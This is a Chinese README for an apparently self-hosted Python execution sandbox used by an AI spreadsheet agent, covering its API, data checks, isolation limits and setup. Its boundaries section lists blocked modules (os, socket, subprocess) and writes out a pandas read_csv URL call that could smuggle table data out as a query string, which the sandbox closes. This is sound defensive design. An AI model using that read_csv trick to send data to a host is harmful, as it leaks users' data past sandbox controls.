# sdb（执行沙箱）

给 AI 表格 agent 用的代码执行沙箱。一个镜像一个进程，收一段网格、跑一段代码、回一段网格。

镜像 `repo.local.com/sdb:1.0`，容器 `sdb`，目录 `/root/git/maintenceSh/Docker/sdb-img/`。
站点那边它是「AI 配置」页的「执行沙箱」页签，代码在模块 `modules/sdb_tools/`。

模型写 `transform(rows)`，进出都是二维数组；文件永远不进沙箱，原始 xlsx 留在站点，PHP 用
`excel.php` 解析成网格再传过来 —— 沙箱只认格子，不认文件，所以它不用关心下一份账单长什么样。

## 接口

```
GET  /health   → {"ok": true, "pandas": "2.3.3"}
GET  /version  → {"name": "sdb", "version": "1.0"}
POST /run      → {"ok": true, "rows": [...], "stats": {"in": 700, "out": 700}, "ms": 320}
```

请求：

```json
{
  "rows": [["日期", "金额"], ["2026-11-30", "¥400.00"]],
  "code": "def transform(rows):\n    ...\n    return out",
  "timeout": 60,
  "checks": [
    {"type": "row_count", "op": ">=", "value": 1},
    {"type": "no_empty", "col": "日期"},
    {"type": "numeric", "col": "金额"},
    {"type": "unique", "col": "单号"},
    {"type": "sum", "col": "金额", "value": 1734.56},
    {"type": "in_set", "col": "类型", "values": ["收入", "支出"]},
    {"type": "regex", "col": "日期", "pattern": "^\\d{4}-\\d{2}-\\d{2}$"}
  ],
  "preview": 20
}
```

`col` 可以写列名，也可以写 0 基的下标。`checks` 全部命中才算 `pass: true`。

响应：

```json
{"ok": true, "rows": [...], "stats": {"in": 4, "out": 4}, "ms": 534,
 "checks": [{"i": 0, "type": "row_count", "pass": true, "actual": 3, "value": 3},
            {"i": 1, "type": "no_empty", "col": "日期", "pass": false, "bad": 1, "samples": [[4, ""]]}],
 "pass": false, "total_rows": 4, "truncated": true}
```

`samples` 里的行号是原表行号（1 基，含表头），直接对得上 Excel。
`preview: 20` 只回前 20 行，`total_rows` 给真实行数 —— 模型下一步看几行就够了，别把 700 行搬回去吃 token。

失败一律 `{"ok": false, "error": "..."}`，不抛 500：

| 情形 | 返回 |
|---|---|
| 没定义 transform | `RuntimeError: 必须定义 transform(rows) 函数，返回新的二维数组` |
| 用了黑名单模块 | `ImportError: 沙箱不允许使用模块：os` |
| 想读写文件/URL | `ValueError: 沙箱里没有文件系统：read_csv('http://...') 被拒绝` |
| 死循环 / 吃满内存 | `执行超时或超过资源上限，已终止（信号 9）` |
| 普通报错 | `ValueError: ...`（带类型名，方便模型自己改） |

**`ok` 和 `pass` 是两件事**：`ok=false` 是代码炸了；`ok=true, pass=false` 是跑通了但不合格。
后者要把没过的那几条 + `samples` 喂回模型让它改 —— 这个循环在 PHP 侧做，沙箱只管如实判定。

有 `X-Sandbox-Token` 头且环境变量 `SANDBOX_TOKEN` 非空时，两者必须一致。

## 边界

- 不存文件：任务目录跑完即删，容器不挂任何卷，根文件系统只读
- 不出网：**靠宿主 iptables**（`up.sh` 里那条 DOCKER-USER 规则），不靠 `internal` 网络 ——
  `internal` 下端口映射会失效，实测 `health=000`，那是条死路
- 不信任代码：builtins 收窄 + import 白名单（禁 os/sys/socket/subprocess/pathlib）+ 子进程 +
  rlimit（1GB 内存 / CPU = 超时+5 / 64MB 文件 / 64 进程）+ 超时
- 读不到也写不进文件：pandas 的 `read_*` / `ExcelFile` 全被包了一层，给任何路径直接报错。
  这是补 `import` 白名单唯一的真口子 —— pandas 内部早就把 urllib 加载好了，
  `pd.read_csv('http://内网/?data=...')` 能把表里的数据当查询串发出去，白名单根本看不见
- 一次一个任务（串行），单任务上限：32MB 请求体、40 万单元格、1GB 内存、300 秒

## 启动

```bash
./up.sh          # 建网络 → 加防火墙规则 → 起容器 → 探活
docker-compose logs -f
docker-compose down
```

别直接 `docker-compose up`：出站那条规则要跟着固定 IP `172.30.99.2` 一起加，`up.sh` 干的就是这件事。

端口默认只绑 `127.0.0.1`。站点在另一台机器上（比如 Windows 上的本地 WAMP）时：

```bash
BIND=0.0.0.0 SANDBOX_TOKEN=<一串随机> ./up.sh
# 然后把同一个 token 填进站点：AI 配置 → 执行沙箱 → 令牌
```

**露到内网就一定要有令牌**：这个接口能跑任意 Python，裸奔等于把执行能力交给整个内网。

## 排错备忘

- `preexec_fn` 设 rlimit → 多线程 HTTP 服务里 fork 后撞锁，子进程全挂死（症状：所有请求都超时，
  但手工进容器跑 `runner.py` 只要 0.6 秒）。已改为 runner 自设。
- `internal: true` 和 `ports` 不能共存，见上。
- 换端口别撞 18090（宿主机上有个无关的 `sip_bot.py` 占着）。

## 已知取舍

- 串行执行：资源可预测，代价是并发排队。真要并发就多起实例，前面加个队列，别在这个进程里开并发。
- `guard.py` 是第二道门，不是唯一防线；真正的隔离靠容器（只读根、无网、非 root、无挂载）。
- `pandas` 是为了让模型写表格变换更稳；没有它模型只能手写循环，出错率高一个数量级。
- 沙箱只判"这一版结果合不合格"，**自己不会改代码**。改是模型的事，循环在 PHP 侧：
  拿 `pass=false` 的条目和 `samples` 回去让它重写，最多三轮。
- 配方库在**站点侧**（`sdb_recipe` 表）：指纹 + 代码，同类表第二次直接跑、不调模型。
  沙箱不知道配方这回事，它每次只认"这段代码 + 这些数据"。
